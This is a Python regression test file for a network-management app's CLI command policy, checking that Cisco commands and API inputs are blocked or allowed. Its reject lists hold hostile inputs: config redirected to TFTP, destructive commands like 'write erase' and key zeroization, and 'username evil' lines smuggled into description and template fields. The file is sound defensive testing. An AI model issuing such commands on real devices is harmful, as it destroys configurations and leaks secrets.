"""Regression tests for command-policy / command-building security fixes (H2, H3, M10-M17)."""

from datetime import datetime, timedelta, timezone
import os
import tempfile
import threading
import time

if "DATABASE_URL" not in os.environ:
    _tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
    _tmp.close()
    os.environ["DATABASE_URL"] = f"sqlite:///{_tmp.name}"
os.environ.setdefault("ENVIRONMENT", "development")
os.environ.setdefault("SEED_DEMO_DATA", "true")

from fastapi.testclient import TestClient  # noqa: E402
import pytest  # noqa: E402
from sqlalchemy import update  # noqa: E402

from app.database import SessionLocal  # noqa: E402
from app.main import app  # noqa: E402
from app.api.approvals import fail_stale_executing  # noqa: E402
from app.models.approval import ChangeRequest  # noqa: E402
from app.services.cli_policy import evaluate_cli_command  # noqa: E402
from app.services.command_safety import (  # noqa: E402
    UnsafeCommandError,
    assert_safe_line,
    assert_safe_lines,
    assert_safe_token,
)


@pytest.fixture(scope="module")
def client():
    with TestClient(app) as c:
        yield c


def _login(client: TestClient, username: str, password: str) -> dict:
    res = client.post(
        "/api/auth/login",
        json={"username": username, "password": password, "auth_source": "local"},
    )
    assert res.status_code == 200, res.text
    body = res.json()
    if body.get("requires_2fa"):  # test_api may have enabled 2FA for seeded users in the shared DB
        res = client.post(
            "/api/auth/verify-2fa",
            json={"challenge_token": body["challenge_token"], "code": body["dev_otp_hint"]},
        )
        assert res.status_code == 200, res.text
        body = res.json()
    return {"Authorization": f"Bearer {body['access_token']}"}


# ---------------- command_safety ---------------- #


@pytest.mark.parametrize("bad", ["a\x15b", "a\nb", "a\rb", "a\tb", "show ?", "ünicode", "x" * 513, "a\x00b", "a\x7fb"])
def test_assert_safe_line_rejects(bad):
    with pytest.raises(UnsafeCommandError):
        assert_safe_line(bad)


def test_assert_safe_line_accepts_and_returns_unchanged():
    for ok in ["show version", "description PC-TEST", "x" * 512, "banner motd ^C hi ^C"]:
        assert assert_safe_line(ok) == ok


def test_assert_safe_lines_and_token():
    assert_safe_lines(["a", "b"])
    with pytest.raises(UnsafeCommandError):
        assert_safe_lines(["a", "b\nc"])
    assert assert_safe_token("Corp_RO-1.x:/") == "Corp_RO-1.x:/"
    for bad in ["", "a b", "a\nb", "a;b", "x" * 65]:
        with pytest.raises(UnsafeCommandError):
            assert_safe_token(bad)


# ---------------- cli_policy: read mode (H2) ---------------- #


@pytest.mark.parametrize(
    "cmd",
    [
        "show clock ; configure terminal ; username evil password x role network-admin ; end",
        "show running-config | redirect tftp://10.0.0.9/x",
        "show\x15relo",
        "show run | append flash:x",
        "show run | tee x",
        "show run > flash:x",
        "ping",
        "ping 10.0.0.1 ; reload",
        "ping evil.example.com",
        "traceroute 10.0.0.1 source Vlan1",
        "show version\nreload",
        "configure terminal",
        "show run | grep x",
        "show ?",
    ],
)
def test_read_mode_rejects(cmd):
    allowed, reason = evaluate_cli_command(cmd, "read")
    assert allowed is False and reason


@pytest.mark.parametrize(
    "cmd",
    [
        "show version",
        "sh run | include vlan",
        "SHOW IP INTERFACE BRIEF",
        "show running-config | section interface",
        "ping 10.0.0.1",
        "traceroute 10.0.0.1",
        "trace 192.168.1.1",
    ],
)
def test_read_mode_accepts(cmd):
    assert evaluate_cli_command(cmd, "read") == (True, None)


READ_MUST_ACCEPT = [
    "show ver | i uptime",
    "show run | inc hostname",
    "show run | sec router ospf",
    "show interfaces | include (Gi|Te)",
    "show running-config | include ^interface",
    "show logging | include %LINK",
    "show run | exclude !",
    "show interfaces Gi1/0/1,Gi1/0/2",
    "show ip int brief |  include up",
    "show interfaces status",
    "show mac address-table | include 0011",
    "show logging | begin Dec",
    "show vlan brief",
    "show cdp neighbors detail",
    "show version | include reload",
    "show run | count interface",
    "show run | c interface",
    "show run | b interface",
    "show run | e shutdown",
    "ping 10.0.0.1",
    "ping 10.0.0.1 repeat 100",
    "ping vrf MGMT 10.0.0.1",
    "traceroute core-sw1",
    "ping 10.0.0.1 source Vlan10 size 1400",
]

READ_MUST_REJECT = [
    "show run | redirect tftp://10.0.0.9/x",
    "show run | redir tftp://x",
    "show run | red tftp://x",
    "show run | tee flash:x",
    "show run | app flash:x",
    "show run | append flash:x",
    "show run | include x | redirect tftp://x",
    "show run | include x | tee flash:x",
    "show run | include x | app flash:x",
    "show run | include x |append flash:x",
    "show run | include a;b",
    "show run | include a\nreload",
    "show run | include \x15",
    "show run | include \x03",
    "show run\x1b",
    "show run\r",
    "show run | include ?",
    "show tech-support | redirect flash:x",
    "show run | grep x",
    "show run | include",
    "show run | include   ",
    "show run |",
    "show run | i",
    "ping 10.0.0.1 ; reload",
    "ping 10.0.0.1 repeat",
    "ping 10.0.0.1 foo bar",
    "ping 10.0.0.1 extended",
    "traceroute bad$host",
    "traceroute core sw1",
    "traceroute core-sw1;reload",
    "reload",
    "copy running-config tftp:",
    "configure terminal",
    "write memory",
]

# Output of these prints secrets in forms the masker cannot recognise
READ_SECRET_SHOWS = [
    "show snmp community",
    "show snmp comm",
    "sh snmp community",
    "show vtp password",
    "show vtp pass",
    "show standby",
    "show stand",
    "show standby brief",
    "show crypto isakmp key",
    "show crypto isa key",
    "show key chain",
    "show key ch",
    "show archive",
    "show arch",
    "show snmp community | include x",
    # S4: every `show snmp ...`, ntp keys, history all, line-numbered config
    "show snmp",
    "sh snmp",
    "show snmp host",
    "show snmp user",
    "show snmp group",
    "show ntp authentication-keys",
    "show ntp auth",
    "sh nt a",
    "show history all",
    "sh hist all",
    "show running-config linenum",
    "show startup-config linenum",
    "show run linenum",
    "sh start linenum",
    "show run all linenum",
    "show run linenum | include x",
]


@pytest.mark.parametrize("cmd", READ_MUST_ACCEPT)
def test_read_mode_everyday_commands_accepted(cmd):
    assert evaluate_cli_command(cmd, "read") == (True, None), cmd


@pytest.mark.parametrize("cmd", READ_MUST_REJECT)
def test_read_mode_bypasses_rejected(cmd):
    allowed, reason = evaluate_cli_command(cmd, "read")
    assert allowed is False and reason, cmd
    allowed, _ = evaluate_cli_command(cmd, "read", can_unmask=True)
    assert allowed is False, cmd


@pytest.mark.parametrize("cmd", READ_SECRET_SHOWS)
def test_read_mode_secret_shows_need_unmask(cmd):
    allowed, reason = evaluate_cli_command(cmd, "read")
    assert allowed is False and reason, cmd
    allowed, reason = evaluate_cli_command(cmd, "read", can_unmask=False)
    assert allowed is False and reason, cmd
    assert evaluate_cli_command(cmd, "read", can_unmask=True) == (True, None), cmd


# ---------------- cli_policy: config mode (M10, M15) ---------------- #


@pytest.mark.parametrize(
    "cmd",
    [
        "reload",
        "do reload",
        "do relo",
        "do   rel",
        "do\trelo",
        "  DO  RELOAD  ",
        "write erase",
        "wr er",
        "do wr er",
        "erase startup-config",
        "era start",
        "delete flash:x",
        "dele flash:x",
        "format flash:",
        "cry key zer rsa",
        "crypto key zeroize rsa",
        "no usern admin",
        "no username admin",
        "default username admin",
        "no aaa new-model",
        "no enable secret",
        "no ip ssh",
        "no ip ssh version 2",
        "ip ssh version 1",
        "copy running-config tftp:",
        "cop run flash:x",
        "configure replace flash:x",
        "conf repl flash:x",
        "archive download-sw tftp://x",
        "arch downl x",
        "boot system flash:x",
        "config-register 0x2142",
        "license boot level x",
        "tclsh",
        "guestshell enable",
        "event manager applet X",
        "kron policy-list X",
        "debug all",
        "debug ip packet",
        "test crash",
        "install add file x",
        "ip route 0.0.0.0 0.0.0.0 10.0.0.1",
        "no ip route 0.0.0.0 0.0.0.0 10.0.0.1",
        "no ip rout 0.0.0.0 0.0.0.0 Null0",
        "ip route vrf MGMT 0.0.0.0 0.0.0.0 10.0.0.1",
        "ip route 0.0.0.0/0 10.0.0.1",
        "ip route 00.0.0.0 0.0.0.0 10.0.0.1",
        "ipv6 route ::/0 2001:db8::1",
        "description A\x15username evil",
        "description a\x00b",
        "description what?",
    ],
)
def test_config_mode_rejects(cmd):
    allowed, reason = evaluate_cli_command(cmd, "config")
    assert allowed is False and reason, cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "interface Gi1/0/1",
        "description PC-TEST",
        "logging buffered 16384",
        "no ip http server",
        "spanning-tree portfast bpduguard default",
        "ip route 10.0.0.0 255.255.255.0 10.0.0.1",
        "no ip route 10.0.0.0 255.255.255.0 10.0.0.1",
        "switchport access vlan 20",
        "snmp-server location Rack-1",
        "interface Gi1/0/1\ndescription PC-TEST\nno shutdown",
    ],
)
def test_config_mode_accepts(cmd):
    assert evaluate_cli_command(cmd, "config") == (True, None)


CONFIG_BYPASS_REJECT = [
    # B1: pipe / do <exec>
    "do show running-config | redirect tftp://10.0.0.9/x",
    "do show clock | redirect nvram:startup-config",
    "do show run | tee flash:x",
    "do show run | append flash:x",
    "do show run | include x | redirect tftp://x",
    "do zz",
    "do",
    "do factory-reset all",
    "do hw-module module 1 reset",
    "do conf network tftp://x",
    "do configure memory",
    "do telnet 10.0.0.1",
    "do ssh -l x 10.0.0.1",
    "do reload",
    "do do reload",
    "do copy running-config startup-config",
    "do write memory | redirect tftp://x",
    "do show snmp community",
    # B2: default == no
    "default aaa new-model",
    "default enable secret",
    "default ip ssh version 2",
    "default username x",
    # B3: new first-token blocks
    "alias exec x reload",
    "archive",
    "archive path flash:x",
    "factory-reset all",
    "redundancy",
    "hw-module module 1 reset",
    "configure terminal",
    "conf term",
    "python",
    "run",
    "telnet 10.0.0.1",
    "ssh -l x 10.0.0.1",
    "rollback",
    # B4: default route lock
    "no ip route *",
    "default ip route 0.0.0.0 0.0.0.0 10.0.0.1",
    "no ipv6 route ::/0 2001:db8::1",
    "default ipv6 route ::/0 2001:db8::1",
    "ipv6 route ::/0 2001:db8::1",
    "ipv6 route 0::0/0 2001:db8::1",
    "ipv6 route 0:0::/0 2001:db8::1",
    "ipv6 route ::0.0.0.0/0 2001:db8::1",
    "ipv6 route vrf X ::/0 2001:db8::1",
]

CONFIG_MUST_ACCEPT = [
    # config satırında pipe düz metindir (yalnızca "do ..." exec satırlarında yönlendirir)
    "description foo | redirect tftp://x",
    "description a | b",
    "ip as-path access-list 1 permit (65000|65001)",
    "interface Gi1/0/5",
    "description copy-room",
    "description archive room",
    "ip ssh version 2",
    "ip dhcp snooping",
    "logging buffered debugging",
    "ntp server 10.1.1.1",
    "spanning-tree portfast bpduguard default",
    "no ip http server",
    "ip access-list extended X",
    "permit ip any any",
    "remark copy of policy",
    "router ospf 1",
    "route-map X permit 10",
    "redistribute static",
    "ro",
    "ar",
    "arp 10.0.0.1 0011.2222.3333 arpa",
    "ip route 10.20.0.0 255.255.0.0 10.0.0.1",
    "ipv6 route 2001:db8::/32 2001:db8::1",
    "default interface Gi1/0/5",
    "do show running-config | include hostname",
    "do show clock",
    "do show version | include reload",
    "do write memory",
    "do wr",
]


@pytest.mark.parametrize("cmd", CONFIG_BYPASS_REJECT)
def test_config_mode_bypasses_rejected(cmd):
    allowed, reason = evaluate_cli_command(cmd, "config")
    assert allowed is False and reason, cmd


@pytest.mark.parametrize("cmd", CONFIG_MUST_ACCEPT)
def test_config_mode_no_false_positives(cmd):
    assert evaluate_cli_command(cmd, "config") == (True, None), cmd


def test_default_route_messages_agree():
    allowed, reason = evaluate_cli_command("ip route 0.0.0.0 0.0.0.0 10.0.0.1", "config")
    assert not allowed and "konsol" in reason and "Static Route ekranından" not in reason


# ---------------- security round 3: S1 S2 S3 S4 S7 N4 ---------------- #

S1_REJECT = [
    'show run | include community | cut -d " " -f 3',
    "show run | i . | sscp host x",
    "show run | i . | email x",
    "show run | i x | sed s/a/b/",
    "show run | i x | awk x",
    "show run | i x | vsh",
    "show run | i x | tr a b",
    "show run | i x | json",
    "show run | i x| tee tftp://1.1.1.1/x",
    "show run | i x |tee flash:x",
    "show run | i a | b",
    "show run | i a |",
    "show run | i x| y",
]

S1_ACCEPT = [
    "show interfaces | include (Gi|Te)",
    "show run | include banner|password",
    "show ip int brief |  include up",
    "show run | exclude !",
    "show interfaces | include up|down",
    "show run | section (router|interface)",
]

N4_REJECT = [
    "ping 10.0.0.1 repeat 101",
    "ping 10.0.0.1 repeat 99999",
    "ping 10.0.0.1 size 9217",
    "ping 10.0.0.1 timeout 11",
    "ping 10.0.0.1 repeat 5 size 100 timeout 99",
    "show file bootflash:x",
    "show file systems",
    "sh fil flash:x",
    "show running-config tftp://10.9.9.9/x",
    "show tech-support ftp://x/y",
]

N4_ACCEPT = [
    "ping 10.0.0.1 repeat 100",
    "ping 10.0.0.1 size 9216",
    "ping 10.0.0.1 timeout 10",
    "ping 10.0.0.1 repeat 5 size 1400 timeout 2",
    "ping 10.0.0.1 repeat 00100",
    "show flash:",
    "show filter",
    "show logging",
    "show history",
]


@pytest.mark.parametrize("cmd", S1_REJECT)
def test_s1_chained_pipes_rejected(cmd):
    for unmask in (False, True):
        allowed, reason = evaluate_cli_command(cmd, "read", unmask)
        assert allowed is False and reason, cmd
    allowed, _ = evaluate_cli_command("do " + cmd, "config", True)
    assert allowed is False, cmd


@pytest.mark.parametrize("cmd", S1_ACCEPT)
def test_s1_regex_alternation_accepted(cmd):
    assert evaluate_cli_command(cmd, "read") == (True, None), cmd


@pytest.mark.parametrize("cmd", N4_REJECT)
def test_n4_read_rejects(cmd):
    for unmask in (False, True):
        assert evaluate_cli_command(cmd, "read", unmask)[0] is False, cmd


@pytest.mark.parametrize("cmd", N4_ACCEPT)
def test_n4_read_accepts(cmd):
    assert evaluate_cli_command(cmd, "read") == (True, None), cmd


S2_REJECT = [
    "end",
    "END",
    "interface Gi1/0/5\nend",
    "end\nshow running-config | redirect tftp://10.9.9.9/x",
    "end\nmore system:running-config",
    "end\nwrite network",
    "end\nrename flash:config.text flash:x",
    "end\nclear line vty 0",
    "end\ntest cable-diagnostics tdr interface Gi1/0/48",
    "exit\nclear line vty 0",  # exit at global level leaves config mode
    "hostname x\nexit\nmore system:running-config",
    "interface Gi1/0/5\nexit\nexit\nclear line vty 0",
    "interface Gi1/0/5\nexit\nexit",
    "exit",
    "abort",
    "quit",
    "do end",
]

S2_ACCEPT = [
    "interface Gi1/0/5\ndescription x\nexit\ninterface Gi1/0/6\nshutdown",
    "vlan 20\nname USERS\nexit",
    "router bgp 65000\naddress-family ipv4\nexit\nexit",
    "ip access-list extended X\npermit ip any any\nexit",
    "line vty 0 4\ntransport input ssh\nexit",
    "interface range Gi1/0/1 - 4\nswitchport mode access\nexit",
]


@pytest.mark.parametrize("cmd", S2_REJECT)
def test_s2_config_body_cannot_leave_config_mode(cmd):
    allowed, reason = evaluate_cli_command(cmd, "config")
    assert allowed is False and reason, cmd


@pytest.mark.parametrize("cmd", S2_ACCEPT)
def test_s2_submode_exit_accepted(cmd):
    assert evaluate_cli_command(cmd, "config") == (True, None), cmd


def test_s2_single_line_end_rejected():
    from app.services.cli_policy import check_config_line

    assert check_config_line("end")
    assert check_config_line("  End ")
    assert check_config_line("description end") is None


S3_REJECT = [
    # (a) bare show with pipes / redirection / secrets
    "show running-config | redirect tftp://10.9.9.9/x",
    "sh run | tee flash:x",
    "sho run | append flash:x",
    "show run | include x | sscp host x",
    "show snmp community",
    "sh snmp",
    "show run linenum",
    "show file bootflash:x",
    # (b) redirection
    "show clock > bootflash:x",
    "foo > flash:x",
    "foo >flash:x",
    "foo >> tftp://1.1.1.1/x",
    "foo > x",
    "foo >scp:x",
    "foo >usb0:x",
    "foo >volatile:x",
    "foo > nvram:x",
    # (c) exec-only first tokens
    "rmdir flash:x",
    "rmd x",
    "move flash:a flash:b",
    "mov a b",
    "source flash:x",
    "load flash:x",
    "echo hi",
    "tar create x",
    "gunzip x",
    "checkpoint x",
    "more system:running-config",
    "mor x",
    "rename flash:a flash:b",
    "ren a b",
    "test aaa group x",
    "tes x",
    "request x",
    "connect x",
    "monitor capture buffer x",
    "mon cap x",
    "switch 1 renumber 2",
    "sw 2 ren 3",
    "write network",
    "wr net",
    "write terminal | redirect flash:x",
    "clear line vty 0",
    "cl line vty 0",
    "clear counters",
    "cli alias name zz wr er",
    "cli alias name zz relo",
    "cli a name zz relo",
    "do clear line vty 0",
]

S3_ACCEPT = [
    "monitor session 1 source interface Gi1/0/1",
    "logging source-interface Vlan10",
    "ip tftp source-interface Vlan10",
    "ntp source Vlan10",
    "snmp-server source-interface informs Vlan10",
    "class-map match-any X",
    "match ip address 101",
    "load-interval 30",
    "mode access",
    "router bgp 65000",
    "neighbor 1.1.1.1 remote-as 65001",
    "tacacs server T1",
    "mtu 9000",
    "switch 1 priority 15",
    "switch 1 provision ws-c3850-48p",
    "switchport mode access",
    "shutdown",
    "monitor session 1 destination interface Gi1/0/2",
    "rmon event 1 log",
    "target-group x",
    "track 1 interface Gi1/0/1 line-protocol",
    "description a > b",
    "description a > flash:x",
    "desc port > uplink",
    "remark a > b",
    "access-list 10 remark a > b",
    "name A > B",
    "snmp-server location Rack > 3",
    "neighbor 1.1.1.1 description to > core",
    "sh clock",
    "show version | include reload",
    "do show clock",
    "clock timezone UTC 0",
    "class X",
]


@pytest.mark.parametrize("cmd", S3_REJECT)
def test_s3_exec_without_do_rejected(cmd):
    for unmask in (False, True):
        allowed, reason = evaluate_cli_command(cmd, "config", unmask)
        # unmask only relaxes the secret-show rows
        if unmask and cmd in ("show snmp community", "sh snmp", "show run linenum"):
            continue
        assert allowed is False and reason, cmd


@pytest.mark.parametrize("cmd", S3_ACCEPT)
def test_s3_legit_config_still_accepted(cmd):
    assert evaluate_cli_command(cmd, "config") == (True, None), cmd


def test_s3_secret_show_in_config_follows_unmask():
    assert evaluate_cli_command("show snmp community", "config", False)[0] is False
    assert evaluate_cli_command("show snmp community", "config", True) == (True, None)


S7_REJECT = [
    "ipv route ::/0 fe80::1",
    "ipv6 route ::/0 fe80::1",
    "no ipv route ::/0 fe80::1",
    "ip route 0.0.0.0 128.0.0.0 10.0.0.1",
    "ip route 128.0.0.0 128.0.0.0 10.0.0.1",
    "no ip route 0.0.0.0 128.0.0.0 10.0.0.1",
    "default ip route 128.0.0.0 128.0.0.0 10.0.0.1",
    "ip route 0.0.0.0/1 10.0.0.1",
    "ip route 128.0.0.0/1 10.0.0.1",
    "ip route vrf X 128.0.0.0 128.0.0.0 10.0.0.1",
    "ipv6 route ::/1 fe80::1",
    "ipv6 route 8000::/1 fe80::1",
    "no ipv6 route 8000::/1 fe80::1",
    "default ipv6 route ::/1 fe80::1",
    "ip default-gateway 10.0.0.1",
    "no ip default-gateway 10.0.0.1",
    "no ip default-gateway",
    "default ip default-gateway 10.0.0.1",
    "ip default-network 10.0.0.0",
    "no ip default-network 10.0.0.0",
    "default ip default-network 10.0.0.0",
]

S7_ACCEPT = [
    "default-information originate",
    "default-information originate always",
    "ip route 10.0.0.0 255.0.0.0 10.0.0.1",
    "ip route 10.0.0.0 255.255.255.0 10.0.0.1",
    "ip route 192.168.0.0 255.255.0.0 10.0.0.1",
    "ip route 10.0.0.0/8 10.0.0.1",
    "ipv6 route 2001:db8::/32 2001:db8::1",
    "ipv6 route fc00::/7 2001:db8::1",
    "ip route 128.0.0.0 192.0.0.0 10.0.0.1",
]


@pytest.mark.parametrize("cmd", S7_REJECT)
def test_s7_default_route_family_locked(cmd):
    allowed, reason = evaluate_cli_command(cmd, "config")
    assert allowed is False and reason, cmd


@pytest.mark.parametrize("cmd", S7_ACCEPT)
def test_s7_other_routes_still_accepted(cmd):
    assert evaluate_cli_command(cmd, "config") == (True, None), cmd


def test_bulk_and_approvals_use_multiline_evaluator():
    # `end` smuggling must be caught on every body entry point, not only the CLI
    from app.services.cli_policy import evaluate_config_commands

    assert evaluate_config_commands(["interface Gi1/0/1", "end", "write network"])
    assert evaluate_config_commands(["interface Gi1/0/1", "exit", "exit", "write network"])
    assert evaluate_config_commands(["interface Gi1/0/1", "exit", "interface Gi1/0/2"]) is None


def test_cli_config_audit_never_stores_secret(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    secret = "S3cr3tVal9"
    r = client.post(
        f"/api/devices/{dev}/cli/execute",
        headers=n,
        json={"command": f"line vty 0 4\npassword {secret}\nlogin", "mode": "config"},
    )
    assert r.status_code == 200 and r.json()["allowed"] is True, r.text
    seen = 0
    for user, pw in (("auditor", "Auditor123!"), ("helpdesk", "Helpdesk123!")):
        h = _login(client, user, pw)
        lst = client.get("/api/logs/audit?limit=500", headers=h)
        assert lst.status_code == 200, (user, lst.text)
        assert secret not in lst.text, user
        seen += "cli_config_execute" in lst.text
        for fmt in ("csv", "json"):
            ex = client.get(f"/api/logs/export/audit?fmt={fmt}", headers=h)
            assert ex.status_code in (200, 403), (user, ex.status_code)
            assert secret not in ex.text, (user, fmt)
    # the neteng's own view must hold the entry, masked
    mine = client.get("/api/logs/audit?limit=500", headers=n).text
    assert "cli_config_execute" in mine and secret not in mine


# ---------------- API ---------------- #


def _first_device_id(client, headers) -> int:
    devs = client.get("/api/devices", headers=headers).json()
    return next(d["id"] for d in devs if d["status"] == "online")


def test_auditor_read_mode_cannot_chain_commands(client):
    h = _login(client, "auditor", "Auditor123!")
    dev = _first_device_id(client, h)
    r = client.post(
        f"/api/devices/{dev}/cli/execute",
        headers=h,
        json={"command": "show clock ; configure terminal", "mode": "read"},
    )
    assert r.status_code == 200
    assert r.json()["allowed"] is False
    ok = client.post(f"/api/devices/{dev}/cli/execute", headers=h, json={"command": "show version", "mode": "read"})
    assert ok.json()["allowed"] is True


def test_helpdesk_port_description_control_char_rejected(client):
    h = _login(client, "helpdesk", "Helpdesk123!")
    dev = _first_device_id(client, h)
    for desc in ["A\u0015username evil privilege 15 secret Pw1", "line1\nusername evil", "what?"]:
        r = client.patch(
            f"/api/devices/{dev}/ports/GigabitEthernet1/0/13",
            headers=h,
            json={"description": desc},
        )
        assert 400 <= r.status_code < 500, (desc, r.status_code, r.text)
        d = client.post(
            f"/api/devices/{dev}/ports/GigabitEthernet1/0/13/dry-run",
            headers=h,
            json={"description": desc},
        )
        assert 400 <= d.status_code < 500


def test_helpdesk_vlan_guard(client):
    h = _login(client, "helpdesk", "Helpdesk123!")
    dev = _first_device_id(client, h)
    for vlan in (1, 1002, 4000):
        r = client.post(
            f"/api/devices/{dev}/ports/GigabitEthernet1/0/12/dry-run",
            headers=h,
            json={"vlan_id": vlan},
        )
        assert r.status_code == 200
        assert r.json()["allowed"] is False, vlan
        p = client.patch(
            f"/api/devices/{dev}/ports/GigabitEthernet1/0/12",
            headers=h,
            json={"vlan_id": vlan},
        )
        assert p.status_code == 403, (vlan, p.text)


def test_approval_with_abbreviated_dangerous_command_rejected_at_creation(client):
    h = _login(client, "helpdesk", "Helpdesk123!")
    dev = _first_device_id(client, h)
    for cmd in ["do relo", "do wr er", "no usern admin"]:
        r = client.post(
            "/api/approvals",
            headers=h,
            json={"title": "Abbrev test", "device_ids": [dev], "commands": [cmd], "save_config": False},
        )
        assert r.status_code == 400, (cmd, r.text)


def test_helpdesk_approval_on_protected_port_rejected(client):
    h = _login(client, "helpdesk", "Helpdesk123!")
    dev = _first_device_id(client, h)
    r = client.post(
        "/api/approvals",
        headers=h,
        json={
            "title": "Protected port",
            "device_ids": [dev],
            "commands": ["interface GigabitEthernet1/0/21", "shutdown"],
            "save_config": False,
        },
    )
    assert r.status_code == 403, r.text


def test_bulk_custom_config_uses_cli_policy(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    for cmds in ["do relo", "no ip rout 0.0.0.0 0.0.0.0 Null0", "ip route vrf X 0.0.0.0 0.0.0.0 10.0.0.1", "no usern admin"]:
        dr = client.post(
            "/api/bulk/dry-run",
            headers=n,
            json={"template_type": "custom_config", "device_ids": [dev], "params": {"commands": cmds}},
        )
        assert dr.status_code == 200 and dr.json()["allowed"] is False, cmds
        ex = client.post(
            "/api/bulk/execute",
            headers=n,
            json={"template_type": "custom_config", "device_ids": [dev], "params": {"commands": cmds}},
        )
        assert ex.status_code == 400, cmds


def test_bulk_template_injection_rejected(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    bad = [
        ("set_ntp", {"primary_ip": "10.0.0.1\nusername evil secret x"}),
        ("set_ntp", {"primary_ip": "10.0.0.1; reload"}),
        ("set_syslog", {"syslog_ip": "10.0.0.1", "trap_level": "debugging\nreload"}),
        ("set_syslog", {"syslog_ip": "1.1.1.1\r\nfoo"}),
        ("set_snmp", {"community": "pub lic"}),
        ("set_snmp", {"community": "public\nusername x"}),
        ("set_snmp", {"location": "Rack\x15x"}),
        ("set_banner", {"banner_text": "hello ^ world"}),
        ("set_banner", {"banner_text": "hello\x15world"}),
    ]
    for tpl, params in bad:
        r = client.post(
            "/api/bulk/dry-run",
            headers=n,
            json={"template_type": tpl, "device_ids": [dev], "params": params},
        )
        assert r.status_code == 400, (tpl, params, r.text)
    good = client.post(
        "/api/bulk/dry-run",
        headers=n,
        json={"template_type": "set_banner", "device_ids": [dev], "params": {"banner_text": "line one\nline two"}},
    )
    assert good.status_code == 200 and good.json()["allowed"] is True
    assert all("\n" not in c for c in good.json()["commands"])


def test_bulk_snmp_community_allows_real_world_strings(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    for community in ["N3tM0n!RO", "p@ss$w0rd#1", "a" * 32]:
        r = client.post(
            "/api/bulk/dry-run",
            headers=n,
            json={"template_type": "set_snmp", "device_ids": [dev], "params": {"community": community}},
        )
        assert r.status_code == 200 and r.json()["allowed"] is True, (community, r.text)
        assert f"snmp-server community {community} RO" in r.json()["commands"]
    for community in ["a" * 33, "bad?x", "bad\x01x", "bad\x7fx", "ünï"]:
        r = client.post(
            "/api/bulk/dry-run",
            headers=n,
            json={"template_type": "set_snmp", "device_ids": [dev], "params": {"community": community}},
        )
        assert r.status_code == 400, (community, r.status_code)


def test_bulk_device_ids_capped(client):
    n = _login(client, "neteng", "NetEng123!")
    r = client.post(
        "/api/bulk/dry-run",
        headers=n,
        json={"template_type": "set_ntp", "device_ids": list(range(1, 202)), "params": {"primary_ip": "10.0.0.1"}},
    )
    assert r.status_code == 422


def test_default_route_add_and_delete_blocked(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    for body in (
        {"destination": "0.0.0.0", "mask": "0.0.0.0", "next_hop": "10.10.1.254"},
        {"destination": "0.0.0.0", "mask": "0.0.0.0", "next_hop": "10.10.1.254", "save_config": False},
    ):
        d = client.post(f"/api/devices/{dev}/routing/static/delete", headers=n, json=body)
        assert d.status_code == 403, d.text
        a = client.post(f"/api/devices/{dev}/routing/static", headers=n, json=body)
        assert a.status_code == 403, a.text
    dr = client.post(
        f"/api/devices/{dev}/routing/static/dry-run",
        headers=n,
        json={"destination": "0.0.0.0", "mask": "0.0.0.0", "next_hop": "10.10.1.254"},
    )
    assert dr.status_code == 200 and dr.json()["allowed"] is False


def test_ospf_area_injection_rejected(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    for area in ["0\nusername evil secret x", "abc", "0 ; reload", "1.2.3", ""]:
        for path in ("ospf", "ospf/delete", "ospf/dry-run"):
            r = client.post(
                f"/api/devices/{dev}/routing/{path}",
                headers=n,
                json={"process_id": 1, "network": "10.99.0.0", "wildcard": "0.0.0.255", "area": area},
            )
            assert r.status_code in (400, 422), (path, area, r.status_code)


def test_acl_policy_fields_and_delete_type_validated(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    r = client.post(
        f"/api/devices/{dev}/policy/acl/delete",
        headers=n,
        json={"acl_name": "X", "acl_type": "extended\nreload", "seq": 10},
    )
    assert r.status_code == 422
    r = client.post(
        f"/api/devices/{dev}/policy/acl/dry-run",
        headers=n,
        json={"acl_name": "X", "action": "permit", "source": "any\nreload"},
    )
    assert 400 <= r.status_code < 500
    r = client.post(
        f"/api/devices/{dev}/policy/acl/dry-run",
        headers=n,
        json={"acl_name": "X", "action": "permit", "source": "10.0.0.0 0.0.0.255"},
    )
    assert r.status_code == 200


def _pending_request(client, headers, title: str, dev: int) -> int:
    req = client.post(
        "/api/approvals",
        headers=headers,
        json={"title": title, "device_ids": [dev], "commands": ["logging buffered 16384"], "save_config": False},
    )
    assert req.status_code == 201, req.text
    return req.json()["id"]


def _race(n: int, fn):
    """Run fn(i) in n threads released together; returns the results in thread order."""
    barrier = threading.Barrier(n)
    out: list = [None] * n

    def worker(i: int):
        barrier.wait(timeout=10)
        out[i] = fn(i)

    threads = [threading.Thread(target=worker, args=(i,)) for i in range(n)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=60)
    assert all(o is not None for o in out), "a worker thread did not finish"
    return out


def test_parallel_approve_executes_exactly_once(client, monkeypatch):
    n = _login(client, "neteng", "NetEng123!")
    a = _login(client, "admin", "Admin123!")
    dev = _first_device_id(client, a)
    rid = _pending_request(client, n, "Parallel approve", dev)

    calls: list[int] = []
    calls_lock = threading.Lock()

    def fake_execute(device_id, commands, *args, **kwargs):
        with calls_lock:
            calls.append(device_id)
        time.sleep(0.3)  # keep the request in `executing` while the other approvers arrive
        return {"device_id": device_id, "hostname": "sw1", "ip": "", "status": "success", "output": "ok", "duration_ms": 1}

    monkeypatch.setattr("app.api.approvals._execute_on_single_device", fake_execute)

    results = _race(6, lambda i: client.post(f"/api/approvals/{rid}/approve", headers=a, json={}))
    codes = sorted(r.status_code for r in results)
    # losers see 409 (claim lost) or 400 (already `executing`/`executed` when they read it)
    assert codes.count(200) == 1, codes
    assert all(c in (400, 409) for c in codes if c != 200), codes
    assert len(calls) == 1, calls  # the device command ran once
    assert next(r for r in results if r.status_code == 200).json()["status"] == "executed"


def test_parallel_approve_reject_cancel_single_winner(client, monkeypatch):
    n = _login(client, "neteng", "NetEng123!")
    a = _login(client, "admin", "Admin123!")
    dev = _first_device_id(client, a)
    rid = _pending_request(client, n, "Parallel mixed", dev)
    calls: list[int] = []

    def fake_execute(device_id, commands, *args, **kwargs):
        calls.append(device_id)
